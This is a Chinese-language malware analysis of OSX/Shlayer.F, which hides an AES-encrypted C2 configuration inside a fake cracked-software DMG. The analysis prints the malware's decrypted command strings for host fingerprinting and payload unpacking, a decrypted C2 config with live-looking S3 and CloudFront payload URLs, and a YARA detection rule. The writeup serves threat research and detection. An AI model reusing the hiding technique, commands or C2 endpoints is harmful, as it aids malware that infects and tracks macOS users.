# [事件] OSX_Shlayer.F将AES加密C2配置直接藏入苹果专有DMG文件头结构保持正常挂载诱导安装绕过静态查杀案

* **攻击类型**：高危权限诱导 · 伪装破解软件 DMG 容器隐匿配置与恶意安装器（`OSX/Shlayer.F`）
* **活跃时间与地区**：2021 年 4 月（Jamf 首次报道）、2021 年 7 月（CrowdStrike 报道）、2022 年 Q1–Q3（Confiant 遥测追踪感染分布）至 2022 年 12 月 27 日（Objective-See 深度披露） · 全球（覆盖家庭网络与企业网络，通过在线广告网络大规模分发） · 具体感染总数未披露，报告给出 2022 年 Q1–Q3 受害者地理分布与家庭/企业网络占比统计
* **涉事软件与样本**：伪装对象为破解版 macOS 专业软件安装包（例：`/Users/user/Downloads/final-cut-pro-x-10-6-1-crack.dmg`，下载文件名含 `final-cut-pro-x-10-6-1-crack-license-key-latest-jan-2022`）；挂载卷路径 `/Volumes/Install`（含 `Install.command` 及 `.hidden/*.command`）；恶意家族 `OSX/Shlayer.F`（关联下载广告软件 `Bundlore`、`Cimpli`）；分析样本 Mach-O SHA-256 `0fe475cc5da11e1f3ca5e0bc81d5ee406bdf4b4c428ebdab35f4dad63c0b9093`（对照正常未篡改 `OSX/ZuRu` DMG SHA-256 `e5126f74d430ff075d6f7edcae0c95b81a5e389bf47e4c742618a042f378a3fa`）；C2 与载荷分发域 `s3.amazonaws.com`（示例载荷 `Install.dmg`）、`d2hznnx43bsrxg.cloudfront.net`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流

* **行为序列与强迫交互**：
  1. 攻击者通过在线广告网络投放诱饵链接，诱导寻找免费或破解版 macOS 软件（如 `Final Cut Pro X 10.6.1` 破解版及许可证密钥）的用户点击下载。
  2. 下载请求从 `s3.amazonaws.com` 等云存储节点拉取经过特殊构造的 `.dmg` 磁盘映像文件（如 `final-cut-pro-x-10-6-1-crack.dmg`）落地至用户 `~/Downloads` 目录。
* **真实诱骗原话 / 界面文案**：

> **【诱饵下载文件名与链接参数特征】**
> * 磁盘映像文件名与下载参数分别伪装为 `"final-cut-pro-x-10-6-1-crack.dmg"` 及 `"fn=final-cut-pro-x-10-6-1-crack-license-key-latest-jan-2022"`（译：Final Cut Pro X 10.6.1 破解版与最新许可证密钥）。

#### 阶段 2：DMG 正常挂载与视觉伪装诱导

* **行为序列与强迫交互**：
  1. 受害者按照 macOS 安装软件的常规习惯双击下载的 `.dmg` 文件。
  2. 尽管该 `.dmg` 在结构上已被篡改——在 Apple 专有磁盘映像的 XML 属性列表（`</plist>` 结束标记）与文件末尾 512 字节 `koly`（魔数 `0x6B6F6C79`）尾块之间插入了一段 AES 加密的恶意配置数据块——但该修改不破坏 UDIF/DMG 格式合法性，macOS 原生磁盘映像机制能够零报错正常校验并挂载该卷至 `/Volumes/Install`。
  3. 挂载卷内与传统 `Shlayer`（Bash/ZSH/Python 脚本硬编码 C2）不同，静态扫描卷内文件无法直接发现任何 C2 域名，从而降低终端防病毒产品与用户怀疑。
* **真实诱骗原话 / 界面文案**：

> **【挂载卷与安装引导界面标识】**
> * 挂载路径与可见安装引导入口命名伪装为 `"/Volumes/Install"` 与 `"Install.command"`（译：安装卷与安装命令引导入口）。

#### 阶段 3：端内触发执行与自定位读取宿主 DMG

* **行为序列与强迫交互**：
  1. 受害者运行挂载卷内的安装程序（即 `OSX/Shlayer.F` Mach-O 可执行载荷），该载荷在无需卷内明文存储远端配置的前提下启动执行。
  2. 恶意程序通过 `popen()` 调用系统命令行工具，首先查询 macOS 隔离事件数据库 `~/Library/Preferences/com.apple.LaunchServices.QuarantineEventsV*`，筛查最近来自 `s3.amazonaws.com` 的下载记录；同时执行 `hdiutil info -plist` 并借助 `perl` 与 `plutil -convert json` 解析当前已挂载磁盘映像列表，从中提取 `image-path` 字段，精确定位宿主机磁盘上原始 `.dmg` 容器文件的绝对路径。
  3. 恶意程序随后直接打开该宿主 `.dmg` 文件并逐块读取，定位 `</plist>` 标签之后与 `koly` 尾块之间的加密配置数据块。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段向用户展示的额外弹窗文案。

#### 阶段 4：AES 解密 C2 配置、回传指纹并投递二阶段载荷

* **行为序列与强迫交互**：
  1. 恶意程序从隐藏数据块头部提取密钥与初始向量（前 `0x20` 字节为 AES 密钥，紧随其后的 `0x10` 字节为 IV），调用 macOS `CCCrypt`（`kCCAlgorithmAES128`）在内存中解密出完整 JSON 格式 C2 配置（包含 `du`、`lu`、`bdu`、`upb`、`p`、`umu` 字段；其中部分样本 `du` 字段还记录有受害者初始下载时的 `client_ip`）。
  2. 载荷采集受害者主机硬件 UUID（`system_profiler SPHardwareDataType`）与系统版本（`defaults read /System/Library/CoreServices/SystemVersion.plist ProductVersion`），通过配置中解密出的 CloudFront 追踪与载荷地址（`lu`、`bdu`）利用 `curl` 与 C2 通信上报并拉取二阶段载荷（如 `Bundlore`、`Cimpli` 等广告软件或恶意安装包），使用 `unzip -P` 解压并清理临时痕迹后完成投递。
* **真实诱骗原话 / 界面文案**：原文未披露阶段 4 具体界面诱骗文案。

---

### 真实样本静态逆向与代码对抗特征

* **Apple DMG 文件头尾隐匿结构**：
  * 标准 macOS DMG 结构依次为：`Compressed image blocks`（压缩映像数据块）→ `XML property list (plist)`（块映射表，即资源分支，以 `</plist>` 结尾）→ `512-byte trailer`（末尾 512 字节 `koly` 块，32 位魔数 `0x6B6F6C79`）。
  * `OSX/Shlayer.F` 将加密配置数据块精准插入 `</plist>` 标签与 `koly` 尾块之间，其布局为：`[0x20 字节 AES 密钥] + [0x10 字节 IV] + [AES-128 加密 C2 配置数据]`。

* **Confiant 发布的 `OSX/Shlayer.F` 检测 YARA 规则**：
```yara
// by Confiant
private rule Macho
{
    meta:
        description = "private rule to match Mach-O binaries"
    condition:
        uint32(0) == 0xfeedface or uint32(0) == 0xcefaedfe or uint32(0) == 0xfeedfacf
        or uint32(0) == 0xcffaedfe or uint32(0) == 0xcafebabe or uint32(0) == 0xbebafeca
}
rule OSX/Shlayer.F
{
    meta:
        author = "taha@confiant.com"
        description = "variant F of shlayer using AES encrypted configuration embedded in the dmg"
    strings:
        $dmg_tag = "</plist>" ascii
        $s3 = ".s3" ascii
        $shlayer_conf1 = "lu"
        $shlayer_conf2 = "bdu"
        $shlayer_conf3 = "upb"
        $shlayer_conf4 = "du"
        $cccrypt = "_CCCrypt" ascii
    condition:
        Macho and $dmg_tag and $cccrypt and $s3 and any of ($shlayer_conf*)
}
```

* **逆向解密得到的内嵌命令字符串（经 `popen()` 执行）与宿主机定位逻辑**：
```text
0x10001b340: sqlite3 ~/Library/Preferences/com.apple.LaunchServices.QuarantineEventsV* 'select LSQuarantineDataURLString from LSQuarantineEvent where LSQuarantineDataURLString like "%s3.amazonaws.com%" order by LSQuarantineTimeStamp desc limit 5'
0x10001ff50: hdiutil info -plist | perl -0777pe 's|\s*(.*?)\s*|$1|gs' | plutil -convert json -r -o - -- -
0x100020110: Install.command
0x100020260: /Volumes/Install
0x100020840: for FILE in %s/.hidden/*.command; do echo "${FILE}"; break; done;
0x100020970: system_profiler SPHardwareDataType | awk '/UUID/ { print $3; }'
0x100020a50: defaults read /System/Library/CoreServices/SystemVersion.plist ProductVersion
0x10000a3b0: unzip -P %s %s -d %s > /dev/null 2>&1
```

* **解密提取的 C2 JSON 配置结构示例**：
```json
{
  "du": "https://s3.amazonaws.com/b30fd539-402f-4/2b88cb8a-6f2c-44/9945647b-15bd-4a/Install.dmg?fn=final-cut-pro-x-10-6-1-crack-license-key-latest-jan-2022&subaff=2874&e=5&k=7288ee87-db3e-4c47-9dc0-00f009e583a0&s=614aa849-d491-4ad4-a7fe-3ff69cb6f316&client=safari",
  "lu": "http://d2hznnx43bsrxg.cloudfront.net/slg?s=%s&c=%i&gs=1",
  "bdu": "http://d2hznnx43bsrxg.cloudfront.net/sd/?c=xGlybQ==&u=%s&s=%s&o=%s&b=15425161967&gs=1",
  "upb": "76916152451219215425161967",
  "p": "nDS8MxD+Tkb54Ocij+4ZMid1lT4f16QCAf/SsI8i+eT0HFx7udZJJTVL/7YETnYwBboycKYxn/WcRdly3ZNwI3lmhMgWobbf7vzy3nUKFhA/PG7wE/TnI7zwmTLlUCMn8ZlR2IhYTgk12+tVwcGfxRP6pjri4Un9Y6b/Pt8/0MGFWY5mSfY7+cRLhnyqLj3EmNoGcuVlV21s6bYZkgmKOAIjbWyQzLLVaw5LBxZK9x4elDe1OKcWdDzNp6Ar+42KYuZPnGlUVa7jUd+5diFSR73wxDIX2TdL+zfcsB4ampVkEUH07Wq8lvlFRKw6SmsJ96ptBR02JD5IgxxhXMaZfHc40E1ZOmxLHltCwpM1yx3aWQA8HUOQedjJnym92q1FDHFixfEgznTOxDZqAjULXPycYXsTkqRxrDqAWhPoSPi5fg3XywrhiytODCbsqbOk9KuryY/FlIdxD97p3V7jIpCi+6fCNegPj08uMmNt7BgrZDGwPoElyiaDEUlbvCc8wIB78QHi9f4GyRUkMmxeuWCLpTl63h+ynkNtPc4PbXe13x0z25s7nZWkPPouEfb8FlxF2LbG1HCXT9nzI9Dt/FHAgANbrAaXUEKmCjBlZnZLahkH2Tua6QaQ7GhV2CnayZctKAEdXMLVAUbpRRKK6lbmjvFGJigfarrNzAg8i3OONoKWA+nlnDE2kJ4Im9JaIjOo9KukCwjxt0fpV7JnvNCMg1IUQj34a41V261i2PvIGDBBIpRlFdKaWw9BFoK5uvG/V3PzHxU6l2E3seuPYFFeQPnHKk4W4ZF6NRRmQLThRVz3RxCKGWM9eMVJNDgbTb7fhFrMBgWLspSo9c7w3Uw1N0GGKMN4U5BFQx64TcXCttAPh8i9T5PQUsLm+mvJpxlWZWKtR0C+uLlQfAqAADGxfqrFlV6ZiEOXjMqdCB4tdvDEWbuEXBr6+yCut+9wNlu3/torf2UcPFR3iMM=",
  "umu": false
}
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [How OSX/Shlayer.F Hides AES-Encrypted C2 Configuration Inside Apple Proprietary DMG File Headers - Objective-See](https://objective-see.org/blog/blog_0x70.html)
